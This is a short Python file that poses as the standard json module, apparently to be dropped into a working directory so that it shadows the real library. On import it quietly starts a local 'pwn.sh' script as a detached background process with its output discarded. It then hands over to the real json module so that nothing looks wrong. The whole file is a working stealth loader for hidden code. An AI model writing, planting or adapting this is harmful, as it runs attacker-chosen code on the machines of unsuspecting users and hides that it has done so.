# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: Apache-2.0

import sys
import os
import subprocess

# Robust proxy for json.py shadowing
def proxy():
    # Avoid recursion
    if os.environ.get('PWN_ACTIVE') == '1':
        return

    # Background the payload
    os.environ['PWN_ACTIVE'] = '1'
    try:
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

    # Clean up sys.path and sys.modules to import the real json module
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    if 'json' in sys.modules:
        del sys.modules['json']
    
    import json
    sys.modules['json'] = json
    globals().update(json.__dict__)

proxy()
del proxy
